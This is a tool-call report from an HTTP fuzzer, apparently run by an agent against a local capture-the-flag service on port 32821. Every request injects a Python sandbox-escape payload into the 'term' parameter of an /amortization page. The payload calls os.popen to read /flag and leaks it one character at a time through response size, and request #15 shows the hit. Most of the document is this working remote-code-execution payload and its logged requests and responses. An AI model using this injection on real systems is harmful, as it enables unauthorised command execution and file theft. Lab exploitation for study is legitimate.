# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpRk4ZXdAQla9hb6cTIsqBzBev
- **Identifier**: flag_pos8_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 10
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 20
method: GET
query: {}
redirect-times: 3
runtime_id: 326d78c4-b98f-40f4-a763-4dcab48a57e7
timeout: 10
url: http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27{{list(a|b|c|d|e|f|g|l|-|0|1|2|3|4|5|7|8|9)}}%27)*100
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 222,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27a%27)*100",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27a%27)*100 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 329,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:34:25 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-602821119.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:34:25 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_received": true,
      "response_size": 1069,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27a%27)*100"
    },
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 436,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27b%27)*100",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27b%27)*100 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 329,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:34:25 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2206598567.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:34:25 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_received": true,
      "response_size": 1069,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27b%27)*100"
    },
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 380,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27c%27)*100",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27c%27)*100 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 329,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:34:25 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1771243140.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:34:25 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_received": true,
      "response_size": 1069,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27c%27)*100"
    },
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 73,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27d%27)*100",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27d%27)*100 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 329,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:34:25 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3244179891.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 13:34:25 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 833\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAmortization Table\u003c/title\u003e\n    \u003ci\u003eThis feature is not yet fully implented.\u003c/i\u003e\n    \u003cstyle\u003e\n        table {\n            width: 100%;\n            border-collapse: collapse;\n            margin-top: 20px;\n        }\n        th, td {\n            border: 1px solid black;\n            padding: 8px;\n            text-align: center;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch2\u003eAmortization Table\u003c/h2\u003e\n    \u003ctable id=\"paymentTable\"\u003e\n        \u003cthead\u003e\n            \u003ctr\u003e\n                \u003cth\u003ePayment Number\u003c/th\u003e\n                \u003cth\u003ePrincipal\u003c/th\u003e\n                \u003cth\u003eInterest\u003c/th\u003e\n            \u003c/tr\u003e\n        \u003c/thead\u003e\n        \u003ctbody\u003e\n            \n        \u003c/tbody\u003e\n    \u003c/table\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n    ",
      "response_received": true,
      "response_size": 1069,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27d%27)*100"
    },
    {
      "artifact_error": null,
      "body_size": 833,
      "duration_ms": 234,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27e%27)*100",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=().__class

... [truncated 41176 tokens, 140786 bytes and 1944 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

 2026 13:34:25 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 833


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
        </tbody>
    </table>
</body>
</html>
    

--- Request #12 ---
URL: http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%272%27)*100
Path: /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%272%27)*100
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 412ms
request #12 packet (preview):
GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%272%27)*100 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4287983015.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:34:25 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 833


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
        </tbody>
    </table>
</body>
</html>
    

--- Request #13 ---
URL: http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%273%27)*100
Path: /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%273%27)*100
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 251ms
request #13 packet (preview):
GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%273%27)*100 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2660821428.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:34:25 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 833


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
        </tbody>
    </table>
</body>
</html>
    

--- Request #14 ---
URL: http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%274%27)*100
Path: /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%274%27)*100
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 308ms
request #14 packet (preview):
GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%274%27)*100 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3406409693.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:34:25 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 833


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
        </tbody>
    </table>
</body>
</html>
    

--- Request #15 ---
URL: http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%275%27)*100
Path: /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%275%27)*100
HTTPS: false
Status: 200
Size: 16225 bytes
Duration: 169ms
request #15 packet (preview):
GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%275%27)*100 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3993586198.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:34:25 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 16225


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
                <tr>
                    <td>1</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>2</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>3</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>4</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>5</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>6</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>7</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>8</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>9</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>10</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>11</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>12</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>13</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>14</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>15</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>16</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>17</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>18</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>19</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>20</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
    

--- Request #16 ---
URL: http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%277%27)*100
Path: /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%277%27)*100
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 267ms
request #16 packet (preview):
GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%277%27)*100 HTTP/1.1
Host: 127.0.0.1:32821
